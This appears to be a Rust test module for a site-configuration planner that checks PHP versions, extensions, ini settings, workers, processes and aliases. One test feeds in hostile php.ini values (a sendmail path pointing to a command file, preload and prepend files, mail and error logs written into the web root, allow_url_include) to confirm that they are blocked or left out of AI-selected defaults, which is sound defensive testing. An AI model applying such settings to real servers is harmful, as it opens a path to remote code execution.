    #[test]
    fn default_selection_of_an_ai_call() {
        let file = json!({ "schema": 2, "php": { "version": "8.3", "ini": { "memory_limit": "1G", "SENDMAIL_PATH": "x.cmd", "opcache.preload": "/x.php", "mail.force_extra_parameters": "-X/www/x.php", "mail.log": "/www/x.php", "opcache.error_log": "/www/x.php", "error_log": "/www/x.php", "allow_url_include": "1" } }, "web_server": "caddy", "scheduler": true, "queue_workers": [{ "label": "a" }, { "label": "b", "enabled": false }] });
        let items = plan(&cfg(file), &record(), "laravel", &Env { php_runtime: Some(runtime()), ..env() });
        assert_eq!(default_keys_for_ai(&items), ["php", "php_ini:memory_limit", "queue_worker:b"]);
        let left: Vec<String> = left_out_for_ai(&items).iter().map(|l| l["key"].as_str().unwrap().to_string()).collect();
        assert_eq!(left.len() + 3, items.iter().filter(|i| i.state == "change").count(), "{left:?}");
        // Turning the scheduler off starts nothing.
        let on = Site { scheduler: Some(json!({ "enabled": true })), ..record() };
        assert_eq!(default_keys_for_ai(&plan_of(json!({ "scheduler": false }), &on, &env(), "laravel")), ["scheduler"]);
    }

    #[test]
    fn worker_patches() {
        let site = Site { queue_workers: vec![json!({ "id": "keep", "label": "user-worker", "enabled": true }), json!({ "id": "w1", "label": "emails", "enabled": true, "queue": "emails" })], ..record() };
        let config = cfg(json!({ "schema": 1, "php": "8.3", "queue_workers": [{ "label": "Emails", "queue": "high" }, { "label": "reports", "tries": 1 }] }));
        let items = plan(&config, &site, "laravel", &env());
        let all: BTreeSet<String> = items.iter().map(|i| i.key.clone()).collect();
        let w = patches(&config, &site, &items, &all).queue_workers.unwrap();
        assert_eq!(w.len(), 3);
        assert_eq!(w[0], json!({ "id": "keep", "label": "user-worker", "enabled": true }));
        assert_eq!((w[1]["id"].clone(), w[1]["label"].clone(), w[1]["queue"].clone()), (json!("w1"), json!("emails"), json!("high")));
        assert_eq!((w[2]["label"].clone(), w[2]["tries"].clone(), w[2]["enabled"].clone()), (json!("reports"), json!(1), json!(true)));
        let id = w[2]["id"].as_str().unwrap();
        assert!(id.len() == 8 && id.bytes().all(|b| b.is_ascii_hexdigit()), "{id}");
        let p = patches(&config, &site, &items, &BTreeSet::from(["queue_worker:reports".to_string()]));
        assert_eq!((p.php.clone(), p.domain.clone(), p.aliases.clone(), p.scheduler), (None, None, None, None));
        assert_eq!(p.queue_workers.unwrap().iter().map(|w| w["label"].as_str().unwrap().to_string()).collect::<Vec<_>>(), ["user-worker", "emails", "reports"]);
    }

    #[test]
    fn process_env_names_keep_their_values() {
        let site = Site { processes: vec![json!({ "id": "p1", "label": "vite", "command": "npm run dev", "enabled": true, "restart": "always", "env": { "TOKEN": "secret", "MODE": "dev" } })], ..record() };
        let config = cfg(json!({ "schema": 1, "processes": [{ "label": "vite", "command": "npm run dev", "enabled": true, "restart": "always", "env": { "TOKEN": "", "MODE": "" } }] }));
        let items = plan(&config, &site, "laravel", &env());
        assert_eq!(items[0].state, "same", "{items:?}");
        let p = patches(&config, &site, &items, &BTreeSet::from(["process:vite".to_string()]));
        assert_eq!(p.processes, None, "a same row is never written");
        let config = cfg(json!({ "schema": 1, "processes": [{ "label": "vite", "command": "npm run watch", "env": { "TOKEN": "", "NEW": "x" } }] }));
        let items = plan(&config, &site, "laravel", &env());
        let p = patches(&config, &site, &items, &BTreeSet::from(["process:vite".to_string()]));
        assert_eq!(p.processes.unwrap()[0]["env"], json!({ "TOKEN": "secret", "NEW": "x" }));
    }

    fn runtime() -> PhpRuntime {
        PhpRuntime {
            version: "8.3.30".into(),
            enabled: vec!["ctype".into(), "mbstring".into(), "intl".into()],
            available: vec!["ctype".into(), "mbstring".into(), "intl".into(), "pdo_pgsql".into(), "redis".into()],
            modules_known: true,
            ini: vec![("memory_limit".into(), "128M".into()), ("display_errors".into(), "On".into())],
            ..Default::default()
        }
    }

    fn plan_rt(config: Value, e: Env, framework: &str) -> Vec<Item> {
        let mut v = config;
        v["schema"] = json!(2);
        plan(&cfg(v), &record(), framework, &e)
    }

    #[test]
    fn php_extensions_and_ini() {
        let e = || Env { php_runtime: Some(runtime()), ..env() };
        let items = plan_rt(json!({ "php": { "extensions": ["intl", "pdo_pgsql", "sodium"] } }), e(), "laravel");
        let got: Vec<(&str, &str, Option<&str>, Option<&str>)> = items.iter().map(|i| (i.key.as_str(), i.state, i.current.as_deref(), i.php_version.as_deref())).collect();
        assert_eq!(got, [("php_extension:intl", "same", Some("on"), Some("8.3.30")), ("php_extension:pdo_pgsql", "change", Some("off"), Some("8.3.30")), ("php_extension:sodium", "blocked", Some("off"), Some("8.3.30"))]);
        assert_eq!(items[2].reason, Some(Reason::new("phpExtensionUnavailable", &[("ext", "sodium"), ("version", "8.3.30")])));
        let unknown = Env { php_runtime: Some(PhpRuntime { modules_known: false, ..runtime() }), ..env() };
        let items = plan_rt(json!({ "php": { "extensions": ["tokenizer", "pdo_pgsql"] } }), unknown, "laravel");
        let got: Vec<(&str, &str, Option<&str>)> = items.iter().map(|i| (i.key.as_str(), i.state, i.reason.as_ref().map(|r| r.code))).collect();
        assert_eq!(got, [("php_extension:tokenizer", "blocked", Some("phpExtensionUnknown")), ("php_extension:pdo_pgsql", "change", None)]);
        let items = plan_rt(json!({ "php": { "ini": { "memory_limit": "512M", "display_errors": "1", "date.timezone": "UTC", "auto_prepend_file": "/x.php" } } }), e(), "laravel");
        let got: Vec<(&str, &str, Option<&str>, &str)> = items.iter().map(|i| (i.key.as_str(), i.state, i.current.as_deref(), i.wanted.as_str())).collect();
        assert_eq!(
            got,
            [
                ("php_ini:memory_limit", "change", Some("128M"), "512M"),
                ("php_ini:display_errors", "same", Some("On"), "1"),
                ("php_ini:date.timezone", "change", None, "UTC"),
                ("php_ini:auto_prepend_file", "blocked", None, "/x.php"),
            ]
        );
        assert_eq!(items[3].reason, Some(Reason::new("phpIniManaged", &[("key", "auto_prepend_file")])));
    }

    #[test]
    fn shared_php_changes_stay_out_of_the_default() {
        let shared = Env { php_runtime: Some(PhpRuntime { shared_with: vec!["blog".into(), "crm".into()], ..runtime() }), ..env() };
        let items = plan_rt(json!({ "php": { "version": "8.3", "extensions": ["pdo_pgsql"], "ini": { "memory_limit": "512M" } }, "scheduler": true }), shared, "laravel");
        assert_eq!(items.iter().find(|i| i.key == "php_extension:pdo_pgsql").unwrap().shared_with, ["blog", "crm"]);
        assert_eq!(items.iter().find(|i| i.key == "php_ini:memory_limit").unwrap().shared_with, ["blog", "crm"]);
        assert_eq!(default_keys(&items), ["php", "scheduler"]);
        assert_eq!(default_keys(&plan_rt(json!({ "php": { "extensions": ["pdo_pgsql"] } }), Env { php_runtime: Some(runtime()), ..env() }, "laravel")), ["php_extension:pdo_pgsql"]);
        let i = one(plan_rt(json!({ "php": { "extensions": ["intl"] } }), Env { php_runtime: Some(runtime()), ..env() }, "nextjs"));
        assert_eq!((i.state, i.reason.unwrap().code), ("blocked", "notPhpSite"));
        let i = one(plan_rt(json!({ "php": { "ini": { "memory_limit": "1G" } } }), env(), "laravel"));
        assert_eq!((i.state, i.reason.unwrap().code), ("blocked", "phpRuntimeMissing"));
    }

    #[test]
    fn php_runtime_under_frankenphp() {
        let fp = || Env { web_server: "frankenphp".into(), frankenphp_extensions: Some(vec!["ctype".into(), "mbstring".into()]), php_runtime: Some(runtime()), ..env() };
        let items = plan_rt(json!({ "php": { "extensions": ["intl", "pdo_pgsql", "mbstring"], "ini": { "memory_limit": "512M" } } }), fp(), "laravel");
        let got: Vec<(&str, &str, Option<&str>)> = items.iter().map(|i| (i.key.as_str(), i.state, i.reason.as_ref().map(|r| r.code))).collect();
        assert_eq!(
            got,
            [
                ("php_extension:intl", "blocked", Some("phpExtensionFrankenphp")),
                ("php_extension:pdo_pgsql", "change", Some("phpExtensionFrankenphp")),
                ("php_extension:mbstring", "same", None),
                ("php_ini:memory_limit", "change", Some("phpIniFrankenphp")),
            ]
        );
        let unread = Env { web_server: "frankenphp".into(), php_runtime: Some(runtime()), ..env() };
        assert_eq!(one(plan_rt(json!({ "php": { "extensions": ["intl"] } }), unread, "laravel")).state, "same");
    }

    #[test]
    fn runtime_steps() {
        let config = cfg(json!({ "schema": 2, "php": { "extensions": ["intl", "pdo_pgsql", "redis"], "ini": { "memory_limit": "512M", "date.timezone": "UTC" } } }));
        let items = plan(&config, &record(), "laravel", &Env { php_runtime: Some(runtime()), ..env() });
        let sel: BTreeSet<String> = ["php_extension:intl", "php_extension:pdo_pgsql", "php_ini:memory_limit"].iter().map(|s| s.to_string()).collect();
        assert_eq!(
            php_runtime_steps(&config, &items, &sel),
            [RuntimeStep { version: "8.3.30".into(), extensions: vec![("php_extension:pdo_pgsql".into(), "pdo_pgsql".into())], ini: vec![("php_ini:memory_limit".into(), "memory_limit".into(), "512M".into())] }]
        );
    }

    #[test]
    fn php_target_version() {
        let installed: Vec<String> = vec!["8.2.1".into(), "8.3.9".into(), "8.3.30".into()];
        let c = |php: Option<&str>| ProjectConfig { schema: 2, php: php.map(str::to_string), ..Default::default() };
        let pinned = |v: &str| Site { php: Some(v.into()), ..record() };
        assert_eq!(php_target(&c(Some("8.3")), &pinned("8.3.9"), &installed, Some("8.2.1"), false).as_deref(), Some("8.3.9"));
        assert_eq!(php_target(&c(Some("8.3")), &record(), &installed, Some("8.2.1"), false).as_deref(), Some("8.3.30"));
        assert_eq!(php_target(&c(Some("8.5")), &record(), &installed, Some("8.2.1"), false), None);
        assert_eq!(php_target(&c(None), &pinned("8.3.9"), &installed, Some("8.2.1"), false).as_deref(), Some("8.3.9"));
        assert_eq!(php_target(&c(None), &record(), &installed, Some("8.2.1"), false).as_deref(), Some("8.2.1"));
        assert_eq!(php_target(&c(None), &record(), &[], Some("8.4.21"), false), None);
        assert_eq!(php_target(&c(Some("8.3")), &pinned("8.2.1"), &installed, Some("8.2.1"), true).as_deref(), Some("8.2.1"));
    }

    fn owned() -> Site {
        Site {
            aliases: vec!["admin.shop.test".into(), "mine.shop.test".into()],
            queue_workers: vec![json!({ "id": "w1", "label": "emails", "enabled": true }), json!({ "id": "w2", "label": "by-hand", "enabled": true })],
            processes: vec![json!({ "id": "p1", "label": "vite", "command": "npm run dev", "enabled": true })],
            project_config_managed: Some(json!({ "queue_workers": [{ "id": "w1", "label": "emails" }], "processes": [{ "id": "p1", "label": "vite", "origin": "local" }], "aliases": [{ "host": "admin.shop.test" }] })),
            ..record()
        }
    }

    #[test]
    fn removal_only_for_owned_resources() {
        let items = plan(&cfg(json!({})), &owned(), "laravel", &env());
        let got: Vec<(&str, &str, bool)> = items.iter().map(|i| (i.key.as_str(), i.state, i.local)).collect();
        assert_eq!(got, [("remove:queue_worker:emails", "remove", false), ("remove:process:vite", "remove", true), ("remove:alias:admin.shop.test", "remove", false)]);
        assert_eq!((items[0].reason.as_ref().map(|r| r.code), items[0].wanted.as_str()), (Some("removedFromFile"), ""));
        assert_eq!(items[1].to_json()["origin"], "local");
        assert!(default_keys(&items).is_empty());
        let kept = plan(&cfg(json!({ "queue_workers": [{ "label": "EMAILS" }], "processes": [{ "label": "vite", "command": "npm run dev" }], "aliases": ["admin.shop.test"] })), &owned(), "laravel", &env());
        assert!(kept.iter().all(|i| i.state != "remove" && i.state != "adopt"), "{kept:?}");
    }

    #[test]
    fn stale_and_legacy_records() {
        let stale = Site {
            queue_workers: vec![json!({ "id": "w1", "label": "emails-renamed", "enabled": true })],
            processes: vec![json!({ "id": "p9", "label": "vite", "command": "npm run dev", "enabled": true })],
            aliases: vec!["mine.shop.test".into()],
            ..owned()
        };
        assert_eq!(managed(&stale), Managed::default());
        assert!(ownership(&cfg(json!({})), &stale).is_empty());
        let legacy = Site { project_config_managed: None, ..owned() };
        assert!(ownership(&cfg(json!({})), &legacy).is_empty());
        let items = ownership(&cfg(json!({ "queue_workers": [{ "label": "emails" }], "aliases": ["mine.shop.test"] })), &legacy);
        let got: Vec<(&str, &str)> = items.iter().map(|i| (i.key.as_str(), i.state)).collect();
        assert_eq!(got, [("adopt:queue_worker:emails", "adopt"), ("adopt:alias:mine.shop.test", "adopt")]);
        assert!(default_keys(&items).is_empty());
    }

    #[test]
    fn patches_drop_exactly_the_selected_removals() {
        let config = cfg(json!({ "aliases": ["new.shop.test"] }));
        let items = plan(&config, &owned(), "laravel", &env());
        let sel: BTreeSet<String> = ["remove:queue_worker:emails", "remove:alias:admin.shop.test", "aliases"].iter().map(|s| s.to_string()).collect();
        let p = patches(&config, &owned(), &items, &sel);
        assert_eq!(p.queue_workers.unwrap().iter().map(|w| w["id"].as_str().unwrap().to_string()).collect::<Vec<_>>(), ["w2"]);
        assert_eq!(p.processes, None);
        assert_eq!(p.aliases, Some(vec!["mine.shop.test".into(), "new.shop.test".into()]));
        assert_eq!(p.alias_keys, ["aliases", "remove:alias:admin.shop.test"]);
    }

    #[test]
    fn records_what_an_apply_created_and_adopted() {
        let before = Site { queue_workers: vec![json!({ "id": "h1", "label": "by-hand", "enabled": true })], aliases: vec!["old.shop.test".into()], ..record() };
        let config = cfg(json!({ "queue_workers": [{ "label": "by-hand", "tries": 2 }, { "label": "emails" }], "aliases": ["old.shop.test", "new.shop.test"] }));
        let items = plan(&config, &before, "laravel", &env());
        let sel: BTreeSet<String> = ["queue_worker:by-hand", "queue_worker:emails", "aliases", "adopt:alias:old.shop.test"].iter().map(|s| s.to_string()).collect();
        let after = applied(&before, &patches(&config, &before, &items, &sel));
        let m = next_managed(&before, &after, &items, &sel, &|k| k == "queue_worker:emails").unwrap();
        let emails = after.queue_workers.iter().find(|w| w["label"] == "emails").unwrap();
        assert_eq!(m, json!({ "queue_workers": [{ "id": emails["id"], "label": "emails", "origin": "local" }], "aliases": [{ "host": "new.shop.test" }, { "host": "old.shop.test" }] }));
        assert_eq!(next_managed(&record(), &record(), &[], &BTreeSet::new(), &|_| false), None);
    }

    #[test]
    fn local_marks_and_task_infos() {
        let mut items = vec![Item::new("php", "php", None, "8.3", "change"), Item::new("queue_worker", "adopt:queue_worker:emails", None, "", "adopt"), Item::new("alias", "remove:alias:a.test", None, "", "remove")];
        let keys: BTreeSet<String> = ["php", "queue_worker:emails", "remove:alias:a.test"].iter().map(|s| s.to_string()).collect();
        mark_local(&mut items, &keys);
        assert_eq!(items.iter().map(|i| i.local).collect::<Vec<_>>(), [true, true, false]);
        let config = ProjectConfig {
            schema: 3,
            tasks: Some(vec![
                crate::sites::project_tasks::Task { name: "setup".into(), description: Some("Install".into()), commands: vec!["composer install".into()], cwd: None, timeout: None },
                crate::sites::project_tasks::Task { name: "assets".into(), description: None, commands: vec!["npm run build".into()], cwd: Some("web".into()), timeout: Some(30) },
            ]),
            hooks: Some(vec![("post-setup".into(), vec!["setup".into()])]),
            databases: Some(vec![Database { engine: "mysql".into(), name: "x".into() }]),
            ..Default::default()
        };
        let infos: Vec<Value> = task_infos(&config, &BTreeSet::from(["task:assets".to_string()])).iter().map(|t| t.to_json()).collect();
        assert_eq!(
            infos,
            [
                json!({ "name": "setup", "description": "Install", "commands": ["composer install"], "timeout": 600, "hooks": ["post-setup"] }),
                json!({ "name": "assets", "commands": ["npm run build"], "cwd": "web", "timeout": 30, "hooks": [], "origin": "local" }),
            ]
        );
    }
}
